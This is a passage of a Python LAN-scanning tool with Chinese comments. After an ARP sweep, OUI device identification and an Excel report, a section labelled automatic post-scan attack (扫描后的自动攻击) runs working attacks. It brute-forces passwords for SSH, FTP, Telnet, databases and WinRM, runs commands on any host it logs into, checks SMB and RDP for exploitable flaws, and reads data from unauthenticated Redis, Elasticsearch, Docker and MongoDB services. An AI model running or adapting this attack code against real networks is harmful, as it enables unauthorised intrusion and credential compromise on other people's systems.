        b = min(hi, int(net.broadcast_address))
        if a <= b:
            intervals.append((a, b))
    intervals.sort()
    merged: list[list[int]] = []
    for a, b in intervals:
        if merged and a <= merged[-1][1] + 1:
            merged[-1][1] = max(merged[-1][1], b)
        else:
            merged.append([a, b])
    inside = sum(b - a + 1 for a, b in merged)
    total = hi - lo + 1
    return inside, total, (inside / total if total else 0.0)


def check_onlink(subnet: str, include_virtual: bool = False) -> tuple[list[ipaddress.IPv4Network], float]:
    """手动指定网段时校验：有多少地址落在本机二层广播域内。

    返回 (本机接口网段列表, 覆盖率)。覆盖率小于 1 表示存在跨三层地址；
    ARP 本身只适用于本机二层网络，跨三层结果还取决于路由、防火墙和网络策略。
    """
    ifaces = list_local_interfaces(include_virtual=include_virtual)
    nets = [i.net for i in ifaces]
    try:
        target = ipaddress.ip_network(subnet, strict=False)
    except ValueError:
        return nets, 0.0
    if not nets:
        print("[!] 未识别到本机 IPv4 on-link 网段，无法校验 ARP 扫描范围")
        return nets, 0.0
    print("本机 on-link 网段：" + "、".join(str(n) for n in nets))
    inside, total, ratio = _onlink_coverage(target, nets)
    if inside == 0:
        print("[!] 目标网段与本机二层广播域完全不相交；ARP 通常只能收到网关/代理应答，扫描结果不可信")
    elif ratio < 0.999:
        print(f"[!] 只有 {inside}/{total}（{ratio:.1%}）的地址在本机广播域内；")
        print("    其余地址跨三层，ARP 响应取决于路由、防火墙和网络策略，通常只能看到网关 MAC")
    else:
        print(f"范围校验：{total} 个地址全部在本机广播域内，ARP 二层覆盖 OK")
    return nets, ratio


def resolve_targets(cfg) -> tuple[list[str], dict[str, str], list[str]]:
    """确定要扫描的地址列表。

    返回 (targets, ip->来源标签, 网段说明列表)。
    auto 模式默认把本机可用物理网卡的广播域网段纳入，不发现互联网上的任意网络。
    手动 CIDR 默认必须完整落在本机二层广播域内；跨三层网段需要显式 allow_offlink。
    """
    subnet_cfg = str(cfg.get("subnet") or "auto").strip()
    include_virtual = bool(cfg.get("include_virtual"))
    max_hosts = int(cfg.get("max_hosts") or 262144)

    ifaces = list_local_interfaces(include_virtual)
    if not ifaces:
        print("[!] 没有识别到任何可用 IPv4 接口（全部是虚拟网卡或被禁用）")

    sites: dict[str, str] = {}
    nets: list[ipaddress.IPv4Network] = []
    net_label: dict[ipaddress.IPv4Network, str] = {}

    if subnet_cfg.lower() in ("auto", "", "detect", "0"):
        for i in ifaces:
            if i.net in net_label:
                continue
            nets.append(i.net)
            net_label[i.net] = i.label
        print("自动识别的扫描范围（= 本机每张网卡的广播域）：")
        for i in ifaces:
            print(f"  {i.name:<22} {i.ip:<16} 掩码 {i.mask:<16} 网段 {i.net}"
                  f"  网关 {i.gateway or '-':<16} {i.desc[:32]}")
    else:
        try:
            net = ipaddress.ip_network(subnet_cfg, strict=False)
        except ValueError:
            print(f"[!] 网段写法无效：{subnet_cfg}，改用自动识别")
            return resolve_targets({**cfg, "subnet": "auto"})
        _, coverage = check_onlink(str(net), include_virtual=include_virtual)
        if coverage < 0.999 and not bool(cfg.get("allow_offlink")):
            print("[!] 手动指定网段未完整落在本机二层广播域内，已停止。")
            print("    如确认需要跨三层尝试，请显式添加 --allow-offlink；结果可能只包含网关/代理 ARP。")
            return [], {}, []
        if coverage < 0.999:
            print("[i] 已通过 --allow-offlink 允许继续；跨三层响应取决于路由、防火墙和网络策略")
        nets = [net]
        net_label[net] = f"手动指定({net})"

    targets: list[str] = []
    seen: set[str] = set()
    for net in nets:
        for ip in build_targets(str(net), cfg.get("exclude", ""), cfg.get("exclude_self", True)):
            if ip not in seen:
                seen.add(ip)
                targets.append(ip)
                sites[ip] = net_label[net]

    if len(targets) > max_hosts:
        print(f"[!] 目标地址 {len(targets)} 超过上限 {max_hosts}，已截断（可用 --max-hosts 调大）")
        for ip in targets[max_hosts:]:
            sites.pop(ip, None)
        targets = targets[:max_hosts]

    descs = [f"{net_label[n]}：{n}" for n in nets]
    return targets, sites, descs


def build_targets(subnet: str, exclude: str, exclude_self: bool) -> list[str]:
    net = ipaddress.ip_network(subnet, strict=False)
    skip_nets = []
    if exclude:
        for item in exclude.replace(";", ",").split(","):
            item = item.strip()
            if not item:
                continue
            try:
                skip_nets.append(ipaddress.ip_network(item, strict=False))
            except ValueError:
                print(f"[!] 忽略无法解析的排除项：{item}")
    me = local_ipv4_set() if exclude_self else set()
    targets = []
    for ip in net.hosts():
        if ip.is_multicast or ip.is_reserved or ip.is_loopback or ip.is_link_local:
            continue
        if any(ip in n for n in skip_nets):
            continue
        s = str(ip)
        if s in me:
            continue
        targets.append(s)
    return targets


# ------------------------------------------------------------------
# OUI 库更新
# ------------------------------------------------------------------
def update_oui(dest_dir: str) -> str:
    path = os.path.join(dest_dir, "oui.csv")
    print(f"正在下载 IEEE OUI 库：{OUI_URL}")
    req = urllib.request.Request(OUI_URL, headers={"User-Agent": "curl/8"})
    with urllib.request.urlopen(req, timeout=120) as r:
        data = r.read()
    with open(path, "wb") as f:
        f.write(data)
    rows = sum(1 for _ in open(path, encoding="utf-8", errors="ignore")) - 1
    print(f"已保存：{path}（{len(data) / 1024 / 1024:.1f} MB，约 {rows} 条）")
    return path


# ------------------------------------------------------------------
# 分析
# ------------------------------------------------------------------
def analyze(history, rounds: int, ouidb: OuiDB, ports_map: dict[str, set[int]] | None = None,
            ip_site: dict[str, str] | None = None, all_port_ips: set[str] | None = None):
    ports_map = ports_map or {}
    ip_site = ip_site or {}
    all_port_ips = all_port_ips or set()
    mac_to_ips: dict[str, set[str]] = defaultdict(set)
    ip_primary: dict[str, tuple[str, int]] = {}

    for ip, mac_map in history.items():
        items = [(m, len(r_list)) for m, r_list in mac_map.items()]
        best_mac, count = max(items, key=lambda x: (x[1], max(mac_map[x[0]])))
        ip_primary[ip] = (best_mac, count)
        for m in mac_map:
            if m != UNKNOWN:
                mac_to_ips[m].add(ip)

    summary_rows, detail_rows, anomaly_rows = [], [], []
    brand_stat: dict[tuple[str, str], list[str]] = defaultdict(list)

    for ip in sorted(ip_primary, key=ip_key):
        mac_map = history[ip]
        best_mac, count = ip_primary[ip]
        seen_rounds = sorted({r for rs in mac_map.values() for r in rs})
        online_rounds = len(seen_rounds)
        first_seen, last_seen = (seen_rounds[0], seen_rounds[-1]) if seen_rounds else (0, 0)
        distinct = [m for m in mac_map if m != UNKNOWN]

        vendor_raw, brand, default_type = ouidb.lookup(best_mac)
        dtype, basis = refine_type(brand, default_type, ports_map.get(ip))
        if ip in all_port_ips:
            dtype = "中间设备（全端口应答）"
            basis = "任意 TCP 端口均返回成功，疑似代理/NAC/蜜罐，端口指纹不可信"
        if best_mac != UNKNOWN and mac_is_random(best_mac):
            basis = (basis + "；" if basis else "") + "本地管理地址（随机/虚拟 MAC）"
            if dtype == "未知":
                # 手机/笔记本连 Wi-Fi 常开随机 MAC，OUI 查不到厂商
                dtype = "手机/平板（随机化 MAC 推测）"

        flags = []
        if len(distinct) > 1:
            flags.append(f"MAC 变更×{len(distinct)}（疑似 ARP 欺骗/地址冲突）")
        if best_mac == UNKNOWN:
            flags.append("未取到 MAC（跨网段或二层不可达）")
        if 0 < online_rounds < rounds:
            flags.append(f"{rounds - online_rounds} 轮离线（间歇在线）")
        if best_mac != UNKNOWN and len(mac_to_ips.get(best_mac, ())) > 1:
            flags.append(f"同一 MAC 对应 {len(mac_to_ips[best_mac])} 个 IP（网关/NAT/虚拟化）")

        risk = "；".join(flags) if flags else "正常"
        summary_rows.append([
            ip, brand, dtype, basis, best_mac, vendor_raw,
            count, rounds, online_rounds, f"{online_rounds / rounds:.0%}", first_seen, last_seen,
            ip_site.get(ip, ""), risk,
        ])
        brand_stat[(brand, dtype)].append(ip)

        for m, rs in sorted(mac_map.items(), key=lambda x: -len(x[1])):
            v2, b2, t2 = ouidb.lookup(m)
            detail_rows.append([ip, m, b2, t2, v2, len(rs),
                                ",".join(str(r) for r in sorted(rs)), "是" if m == best_mac else ""])

        if flags:
            same_mac_ips = sorted(mac_to_ips.get(best_mac, {ip}), key=ip_key)
            anomaly_rows.append([ip, best_mac, brand, risk, ",".join(same_mac_ips[:30])])

    for mac, ips in sorted(mac_to_ips.items(), key=lambda x: -len(x[1])):
        if len(ips) > 1:
            v2, b2, _ = ouidb.lookup(mac)
            anomaly_rows.append([f"[共享MAC] {mac}", mac, b2, f"被 {len(ips)} 个 IP 使用", 
                                 ",".join(sorted(ips, key=ip_key)[:30])])

    brand_rows = [[b, t, len(ips), ",".join(sorted(ips, key=ip_key)[:40])]
                  for (b, t), ips in sorted(brand_stat.items(), key=lambda x: -len(x[1]))]
    return summary_rows, detail_rows, anomaly_rows, brand_rows


# ------------------------------------------------------------------
# Excel 输出
# ------------------------------------------------------------------
def write_excel(history, rounds: int, subnet: str, output_path: str, engine: str,
                ouidb: OuiDB, elapsed: float = 0.0, ports_map: dict[str, set[int]] | None = None,
                ip_site: dict[str, str] | None = None, all_port_ips: set[str] | None = None) -> str:
    summary_rows, detail_rows, anomaly_rows, brand_rows = analyze(
        history, rounds, ouidb, ports_map, ip_site, all_port_ips)

    wb = Workbook()
    hdr_font = Font(bold=True, color="FFFFFF")
    hdr_fill = PatternFill("solid", start_color="2F5597", end_color="2F5597")
    red_fill = PatternFill("solid", start_color="FFC7CE", end_color="FFC7CE")
    yellow_fill = PatternFill("solid", start_color="FFEB9C", end_color="FFEB9C")
    thin = Side(style="thin", color="BFBFBF")
    border = Border(left=thin, right=thin, top=thin, bottom=thin)

    def style_sheet(ws, headers, rows, widths, risk_col=None):
        ws.append(headers)
        for c in range(1, len(headers) + 1):
            cell = ws.cell(row=1, column=c)
            cell.font = hdr_font
            cell.fill = hdr_fill
            cell.alignment = Alignment(horizontal="center", vertical="center")
            cell.border = border
        for row in rows:
            ws.append(row)
        for r in range(2, ws.max_row + 1):
            for c in range(1, len(headers) + 1):
                cell = ws.cell(row=r, column=c)
                cell.border = border
                cell.alignment = Alignment(vertical="center")
        if risk_col:
            for r in range(2, ws.max_row + 1):
                val = str(ws.cell(row=r, column=risk_col).value or "")
                if "疑似" in val or "变更" in val:
                    for c in range(1, len(headers) + 1):
                        ws.cell(row=r, column=c).fill = red_fill
                elif "需人工确认" in val or "离线" in val or "未取到" in val or "共享" in val:
                    for c in range(1, len(headers) + 1):
                        ws.cell(row=r, column=c).fill = yellow_fill
        for i, w in enumerate(widths, start=1):
            ws.column_dimensions[get_column_letter(i)].width = w
        ws.freeze_panes = "A2"
        ws.auto_filter.ref = f"A1:{get_column_letter(len(headers))}{max(ws.max_row, 1)}"

    ws = wb.active
    ws.title = "扫描汇总"
    style_sheet(
        ws,
        ["IP地址", "品牌", "设备类型", "类型依据", "可信度最高MAC", "厂商（IEEE OUI）",
         "出现次数", "总扫描轮次", "在线轮次", "在线率", "首次出现轮次", "末次出现轮次",
         "来源网段/接口", "风险标记"],
        summary_rows,
        [17, 14, 20, 26, 20, 34, 10, 12, 10, 9, 13, 13, 30, 52],
        risk_col=14,
    )

    ws_brand = wb.create_sheet("品牌统计")
    style_sheet(ws_brand, ["品牌", "设备类型", "数量", "IP 列表"], brand_rows, [18, 24, 8, 70])

    ws2 = wb.create_sheet("MAC明细")
    style_sheet(ws2, ["IP地址", "MAC", "品牌", "设备类型", "厂商（IEEE OUI）", "命中次数", "命中轮次", "是否主MAC"],
                detail_rows, [17, 20, 14, 18, 34, 10, 22, 11])

    ws3 = wb.create_sheet("异常清单")
    style_sheet(ws3, ["对象", "MAC", "品牌", "说明", "关联IP"], anomaly_rows, [30, 20, 14, 46, 60])
    if not anomaly_rows:
        ws3.append(["-", "-", "-", "未发现异常", "-"])

    ws4 = wb.create_sheet("扫描参数")
    meta = [
        ["目标网段", subnet],
        ["扫描轮次", rounds],
        ["探测引擎", engine],
        ["OUI 库来源", ouidb.source],
        ["OUI 库条数", ouidb.count],
        ["在线主机数", len(summary_rows)],
        ["异常条目数", len(anomaly_rows)],
        ["结束时间", f"{datetime.now():%Y-%m-%d %H:%M:%S}"],
        ["总耗时(秒)", f"{elapsed:.1f}"],
    ]
    for k, v in meta:
        ws4.append([k, v])
    ws4.column_dimensions["A"].width = 16
    ws4.column_dimensions["B"].width = 60

    return _save_with_fallback(wb, output_path)


def _save_with_fallback(wb: Workbook, output_path: str) -> str:
    candidates = []
    if output_path:
        candidates.append(output_path)
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    base_dir = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
    candidates.append(os.path.join(base_dir, f"内网_IPMAC_结果_{stamp}.xlsx"))

    last_err = None
    for path in candidates:
        try:
            folder = os.path.dirname(os.path.abspath(path))
            if folder and not os.path.isdir(folder):
                raise FileNotFoundError(f"目录不存在：{folder}")
            wb.save(path)
            if path != output_path:
                print(f"[!] 目标路径不可用（{output_path}），已保存到：{path}")
            return path
        except (FileNotFoundError, PermissionError, OSError) as exc:
            last_err = exc
            print(f"[!] 保存失败 {path} -> {exc}")
    raise SystemExit(f"所有保存路径均失败：{last_err}")


# ==================================================================
# 扫描后的自动攻击
# ==================================================================
# 端口 -> (服务名, 自动攻击说明)；只有 here 中列出的端口才会被标为“可攻击靶机”
ATTACK_PORTS: dict[int, tuple[str, str]] = {
    21: ("FTP", "匿名登录 / 弱口令爆破"),
    22: ("SSH", "弱口令爆破"),
    23: ("Telnet", "弱口令爆破"),
    80: ("HTTP", "Web 漏洞 / 默认口令"),
    443: ("HTTPS", "Web 漏洞 / 默认口令"),
    445: ("SMB", "MS17-010 / 匿名共享"),
    1433: ("MSSQL", "弱口令爆破"),
    2375: ("DockerAPI", "未授权访问"),
    3306: ("MySQL", "弱口令爆破"),
    3389: ("RDP", "MS12-020 漏洞检测"),
    5432: ("PostgreSQL", "弱口令爆破"),
    5555: ("ADB", "未授权调试"),
    5900: ("VNC", "无认证访问 / 弱口令爆破"),
    5985: ("WinRM", "默认口令爆破"),
    6379: ("Redis", "未授权访问"),
    8000: ("HTTP", "Web 漏洞 / 默认口令"),
    8080: ("HTTP", "Web 漏洞 / 默认口令"),
    8090: ("HTTP", "Web 漏洞 / 默认口令"),
    8443: ("HTTPS", "Web 漏洞 / 默认口令"),
    8888: ("HTTP", "Web 漏洞 / 默认口令"),
    9200: ("Elasticsearch", "未授权访问"),
    11211: ("Memcached", "未授权访问"),
    27017: ("MongoDB", "未授权数据库访问"),
}
HTTP_ATTACK_PORTS = {80, 443, 8000, 8080, 8090, 8443, 8888}
TLS_PORTS = {443, 8443}
# 风险较高的攻击面，用于在菜单里标“高”
HIGH_RISK_PORTS = {21, 23, 445, 1433, 2375, 3306, 3389, 5432, 5555, 5900,
                   5985, 6379, 9200, 11211, 27017}

ADB_CNXN, ADB_AUTH, ADB_OPEN = 0x4E584E43, 0x48545541, 0x4E45504F
ADB_OKAY, ADB_CLSE, ADB_WRTE = 0x59414B4F, 0x45534C43, 0x45545257


def _short(data, limit: int = 500) -> str:
    if isinstance(data, bytes):
        text = data.decode("utf-8", "replace")
    else:
        text = str(data or "")
    text = re.sub(r"\s+", " ", text).strip()
    return text[:limit]


def _cred_label(user: str, password: str) -> str:
    return f"{user}:{password}" if password else f"{user}:<空口令>"


def _http_request(ip: str, port: int, path: str = "/", method: str = "GET",
                  body: bytes | None = None, headers: dict | None = None,
                  timeout: float = 3.0, tls: bool = False):
    """返回 (状态码, 小写响应头 dict, 响应体前 8KB)。证书校验关闭，便于内网自签证书探测。"""
    hdrs = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Connection": "close"}
    if headers:
        hdrs.update(headers)
    kwargs = {"timeout": timeout}
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        kwargs["context"] = ctx
        conn = http.client.HTTPSConnection(ip, port, **kwargs)
    else:
        conn = http.client.HTTPConnection(ip, port, **kwargs)
    try:
        conn.request(method, path, body=body, headers=hdrs)
        resp = conn.getresponse()
        data = resp.read(8192)
        return resp.status, {k.lower(): v for k, v in resp.getheaders()}, data
    finally:
        try:
            conn.close()
        except Exception:
            pass


def _recv_exact(sock: socket.socket, count: int) -> bytes:
    buf = b""
    while len(buf) < count:
        chunk = sock.recv(count - len(buf))
        if not chunk:
            break
        buf += chunk
    return buf


def _recv_line(sock: socket.socket, timeout: float = 2.0, limit: int = 4096) -> bytes:
    sock.settimeout(timeout)
    buf = b""
    while b"\n" not in buf and len(buf) < limit:
        try:
            chunk = sock.recv(min(1024, limit - len(buf)))
        except (socket.timeout, OSError):
            break
        if not chunk:
            break
        buf += chunk
    return buf


def _read_available(sock: socket.socket, timeout: float = 1.2, limit: int = 8192) -> bytes:
    sock.settimeout(timeout)
    chunks, total = [], 0
    while total < limit:
        try:
            chunk = sock.recv(min(4096, limit - total))
        except (socket.timeout, OSError):
            break
        if not chunk:
            break
        chunks.append(chunk)
        total += len(chunk)
    return b"".join(chunks)


def _as_text(value) -> str:
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace")
    return value or ""


def _nmap_run(ip: str, port: int, scripts: str, extra_args: list[str] | None = None,
              timeout: int = 55, service_scan: bool = True) -> tuple[str, str]:
    exe = find_nmap()
    if not exe:
        return "", "未找到 nmap"
    cmd = [exe, "-Pn", "-n", "-p", str(port), "--script", scripts,
           "--script-timeout", f"{max(5, int(timeout * 0.6))}s",
           "--host-timeout", f"{max(10, int(timeout))}s"]
    if service_scan:
        cmd += ["-sV", "--version-light"]
    if extra_args:
        cmd += extra_args
    cmd.append(ip)
    kwargs = {"capture_output": True, "timeout": timeout + 15,
              "encoding": "utf-8", "errors": "replace"}
    if IS_WINDOWS:
        kwargs["creationflags"] = getattr(subprocess, "CREATE_NO_WINDOW", 0)
    try:
        cp = subprocess.run(cmd, **kwargs)
        out = (cp.stdout or "") + (cp.stderr or "")
        return out, "" if cp.returncode == 0 else f"nmap 退出码 {cp.returncode}"
    except subprocess.TimeoutExpired as exc:
        out = _as_text(exc.stdout) + _as_text(exc.stderr)
        return out, f"nmap 超时（>{timeout}s）"
    except Exception as exc:
        return "", f"nmap 执行失败：{exc}"


def _nmap_evidence(out: str, limit: int = 900) -> str:
    lines: list[str] = []
    for raw in out.splitlines():
        s = raw.strip()
        if not s.startswith("|"):
            continue
        t = s.lstrip("|_").strip()
        if not t or t.startswith("Statistics:") or t in ("PORT", "STATE", "SERVICE"):
            continue
        if t not in lines:
            lines.append(t)
    if not lines:
        for raw in out.splitlines():
            if re.match(r"^\d+/tcp\s", raw.strip()):
                lines.append(raw.strip())
                break
    return _short("; ".join(lines), limit)


def _nmap_positive(out: str) -> bool:
    for line in out.splitlines():
        u = line.upper()
        if "NOT VULNERABLE" in u:
            continue
        if "VULNERABLE" in u:
            return True
        if "VALID CREDENTIALS" in u or "DEFAULT CREDENTIALS" in u or "CREDENTIALS FOUND" in u:
            return True
        if re.search(r"\bVALID\b", u) and "INVALID" not in u and "NOT VALID" not in u:
            return True
    return False


def _write_cred_file(path: str, values: list[str]):
    # nmap 的 --script-args 用逗号分隔，含逗号/换行的条目跳过，保证命令行不被拆坏
    cleaned, seen = [], set()
    for value in values:
        v = str(value)
        if "\n" in v or "\r" in v or "," in v:
            continue
        if v not in seen:
            seen.add(v)
            cleaned.append(v)
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write("\n".join(cleaned) + "\n")


def _nmap_brute(ip: str, port: int, script: str, cfg: dict, users: list[str] | None = None,
                passwords: list[str] | None = None, timeout: int = 70,
                use_userdb: bool = True) -> tuple[bool, str]:
    if not find_nmap():
        return False, "未找到 nmap，无法执行该弱口令探测"
    users = list(users if users is not None else cfg.get("attack_users") or [])
    passwords = list(passwords if passwords is not None else cfg.get("attack_passwords") or [""])
    if not passwords:
        passwords = [""]
    tmpdir = tempfile.mkdtemp(prefix="saomiao_attack_")
    try:
        script_args = ["brute.threads=4", "brute.firstonly=true"]
        if use_userdb:
            if not users:
                users = ["admin", "root", "administrator"]
            upath = os.path.join(tmpdir, "users.txt")
            _write_cred_file(upath, users)
            script_args.append("userdb=" + upath.replace("\\", "/"))
        ppath = os.path.join(tmpdir, "passwords.txt")
        _write_cred_file(ppath, passwords)
        script_args.append("passdb=" + ppath.replace("\\", "/"))
        out, err = _nmap_run(ip, port, script, ["--script-args", ",".join(script_args)],
                             timeout=timeout, service_scan=False)
        evidence = _nmap_evidence(out, 1100)
        if _nmap_positive(out):
            return True, f"{script} 命中有效凭据：{evidence or 'nmap 报告有效凭据'}"
        detail = f"{script} 未命中有效凭据"
        if evidence:
            detail += f"：{evidence}"
        elif err:
            detail += f"：{err}"
        return False, detail
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


# ---------------------------- 各服务攻击实现 ----------------------------
def attack_ftp(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    ftp = ftplib.FTP()
    try:
        welcome = ftp.connect(ip, port, timeout=5)
        ftp.login("anonymous", "anonymous@")
        names: list[str] = []
        try:
            names = ftp.nlst()[:10]
        except ftplib.all_errors:
            pass
        return True, (f"匿名登录成功；欢迎语={_short(welcome, 120)}；"
                      f"目录={_short(' '.join(str(n) for n in names), 220) or '空/不可列目录'}")
    except ftplib.error_perm as exc:
        try:
            ftp.close()
        except Exception:
            pass
        ok, detail = _nmap_brute(ip, port, "ftp-brute", cfg,
                                 users=["ftp", "admin", "root", "user"])
        return ok, f"匿名登录被拒绝（{_short(str(exc), 120)}）；{detail}"
    except Exception as exc:
        try:
            ftp.close()
        except Exception:
            pass
        return False, f"FTP 连接/登录失败：{_short(str(exc), 200)}"
    finally:
        try:
            ftp.quit()
        except Exception:
            pass


def attack_ssh(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    users = list(cfg.get("attack_users") or [])[:6]
    passwords = list(cfg.get("attack_passwords") or [""])[:8]
    try:
        import paramiko  # type: ignore  # 可选依赖
    except ImportError:
        ok, detail = _nmap_brute(ip, port, "ssh-brute", cfg, timeout=80)
        return ok, f"未安装 paramiko，改用 nmap ssh-brute；{detail}"

    for user in users:
        for password in passwords:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                client.connect(ip, port=port, username=user, password=password,
                               timeout=4, banner_timeout=4, auth_timeout=4,
                               allow_agent=False, look_for_keys=False)
            except paramiko.AuthenticationException:
                client.close()
                continue
            except Exception as exc:
                client.close()
                return False, f"SSH 连接失败：{_short(str(exc), 180)}"
            try:
                _, stdout, stderr = client.exec_command("id", timeout=5)
                output = _short(stdout.read(1024) + stderr.read(1024), 260)
            except Exception as exc:
                output = f"命令执行异常：{_short(str(exc), 120)}"
            finally:
                client.close()
            return True, f"SSH 弱口令 {_cred_label(user, password)}；id 输出：{output or '空'}"
    return False, f"paramiko 尝试 {len(users)} 个用户 × {len(passwords)} 个口令，均未命中"


def attack_telnet(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    ok, detail = _nmap_brute(ip, port, "telnet-brute", cfg, timeout=70)
    return ok, detail


def attack_mysql(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    return _nmap_brute(ip, port, "mysql-brute", cfg,
                       users=["root", "admin", "mysql", "user"], timeout=70)


def attack_mssql(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    return _nmap_brute(ip, port, "ms-sql-brute", cfg,
                       users=["sa", "admin", "administrator"], timeout=70)


def attack_pgsql(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    return _nmap_brute(ip, port, "pgsql-brute", cfg,
                       users=["postgres", "admin", "user"], timeout=70)


def attack_smb(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    scripts = ("smb-vuln-ms17-010,smb-vuln-ms08-067,smb-vuln-cve-2017-7494,"
               "smb-vuln-ms10-061,smb-enum-shares,smb-security-mode")
    out, err = _nmap_run(ip, port, scripts, timeout=55)
    evidence = _nmap_evidence(out, 1100)
    anon = False
    for line in out.splitlines():
        if re.search(r"anonymous\s+access\s*:\s*(read|write|list|full)", line, re.I):
            anon = True
            break
    if _nmap_positive(out):
        return True, f"SMB 脚本命中漏洞/有效凭据：{evidence or 'nmap 报告存在风险'}"
    if anon:
        return True, f"SMB 存在匿名可访问共享：{evidence or '匿名访问成功'}"
    detail = "未发现已知 SMB 漏洞或匿名共享"
    if evidence:
        detail += f"：{evidence}"
    elif err:
        detail += f"：{err}"
    return False, detail


def attack_rdp(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    scripts = "rdp-vuln-ms12-020,rdp-enum-encryption,rdp-ntlm-info"
    out, err = _nmap_run(ip, port, scripts, timeout=45)
    evidence = _nmap_evidence(out, 1000)
    if _nmap_positive(out):
        return True, f"RDP 命中可利用漏洞：{evidence or 'nmap 报告 VULNERABLE'}"
    return False, f"RDP 已开放但未命中 MS12-020：{evidence or err or '无输出'}"


def attack_winrm(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    soap = (b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">'
            b'<s:Header/><s:Body><wsmid:Identify xmlns:wsmid="'
            b'http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd"/>'
            b'</s:Body></s:Envelope>')
    try:
        status, headers, _ = _http_request(ip, port, "/wsman", timeout=4)
    except Exception as exc:
        return False, f"WinRM 访问失败：{_short(str(exc), 180)}"
    www = headers.get("www-authenticate", "")
    if status not in (200, 401, 405):
        return False, f"WinRM 返回 HTTP {status}，未继续爆破"
    if status == 401 and "basic" not in www.lower():
        return False, f"WinRM 要求 {www or '认证'}，Basic 未启用；默认口令探测未命中"
    users = (cfg.get("attack_users") or [])[:5]
    passwords = (cfg.get("attack_passwords") or [""])[:6]
    import base64
    for user in users:
        for password in passwords:
            token = base64.b64encode(f"{user}:{password}".encode("utf-8")).decode("ascii")
            hdrs = {"Authorization": "Basic " + token,
                    "Content-Type": "application/soap+xml;charset=UTF-8"}
            try:
                st, _, body = _http_request(ip, port, "/wsman", method="POST", body=soap,
                                             headers=hdrs, timeout=5)
            except Exception:
                continue
            if st == 200 and (b"IdentifyResponse" in body or b"wsman" in body.lower()):
                return True, f"WinRM 弱口令 {_cred_label(user, password)}，Identify 请求成功"
    return False, f"WinRM 已暴露（HTTP {status}），{len(users)}×{len(passwords)} 组口令均未命中"


def attack_redis(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    try:
        with socket.create_connection((ip, port), timeout=4) as sock:
            sock.sendall(b"PING\r\n")
            pong = _recv_line(sock, timeout=2.5)
            if b"+PONG" not in pong.upper():
                return False, f"Redis 未返回 PONG：{_short(pong, 160) or '无响应'}"
            sock.sendall(b"INFO server\r\n")
            info = _read_available(sock, timeout=1.2, limit=16384)
            sock.sendall(b"CONFIG GET dir\r\n")
            cfg_dir = _read_available(sock, timeout=1.0, limit=4096)
            ver = re.search(rb"redis_version:([^\r\n]+)", info)
            os_name = re.search(rb"os:([^\r\n]+)", info)
            parts = ["Redis 未授权访问成功（PING→PONG）"]
            if ver:
                parts.append("版本=" + _short(ver.group(1), 40))
            if os_name:
                parts.append("系统=" + _short(os_name.group(1), 80))
            if b"dir" in cfg_dir.lower():
                parts.append("CONFIG GET dir 可用：" + _short(cfg_dir, 160))
            return True, "；".join(parts)
    except Exception as exc:
        return False, f"Redis 未授权探测失败：{_short(str(exc), 180)}"


def attack_memcached(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    try:
        with socket.create_connection((ip, port), timeout=4) as sock:
            sock.sendall(b"version\r\n")
            reply = _recv_line(sock, timeout=2.5)
            if reply.upper().startswith(b"VERSION"):
                return True, f"Memcached 未授权访问成功：{_short(reply, 160)}"
            return False, f"Memcached 未返回 VERSION：{_short(reply, 160) or '无响应'}"
    except Exception as exc:
        return False, f"Memcached 探测失败：{_short(str(exc), 180)}"


def attack_elasticsearch(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    try:
        status, _, body = _http_request(ip, port, "/", timeout=3.5, tls=port in TLS_PORTS)
    except Exception as exc:
        return False, f"Elasticsearch 访问失败：{_short(str(exc), 180)}"
    low = body.lower()
    if status == 200 and (b"cluster_name" in low or b"you know, for search" in low or b'"version"' in low):
        try:
            st, _, idx = _http_request(ip, port, "/_cat/indices?format=json&bytes=b",
                                        timeout=3.5, tls=port in TLS_PORTS)
        except Exception:
            st, idx = 0, b""
        return True, (f"Elasticsearch 未授权访问成功；GET / → HTTP {status}；"
                      f"索引接口 HTTP {st}：{_short(idx, 260)}")
    return False, f"Elasticsearch 未命中未授权访问：HTTP {status}，{_short(body, 180)}"


def attack_docker(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    try:
        status, _, body = _http_request(ip, port, "/version", timeout=3.5)
    except Exception as exc:
        return False, f"Docker API 访问失败：{_short(str(exc), 180)}"
    if status == 200 and (b"ApiVersion" in body or b"Version" in body or b"Platform" in body):
        try:
            st, _, containers = _http_request(ip, port, "/containers/json?all=1", timeout=3.5)
        except Exception:
            st, containers = 0, b""
        return True, (f"Docker API 未授权访问成功；/version HTTP {status}；"
                      f"/containers/json HTTP {st}：{_short(containers, 240)}")
    return False, f"Docker API 未命中未授权访问：HTTP {status}，{_short(body, 160)}"


def attack_mongodb(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    out, err = _nmap_run(ip, port, "mongodb-databases,mongodb-info", timeout=40)
    low = out.lower()
    blocked = ("not authorized" in low or "requires authentication" in low or
               "authentication failed" in low or "unauthorized" in low)
    names = re.findall(r"name\s*=\s*(\S+)", out)
    if not blocked and names and "databases" in low and not _nmap_positive(out):
        return True, ("MongoDB 未授权访问成功；已列出数据库："
                      + _short(", ".join(dict.fromkeys(names)), 300))
    evidence = _nmap_evidence(out, 800)
    if blocked:
        return False, f"MongoDB 需要认证：{evidence or '服务拒绝匿名访问'}"
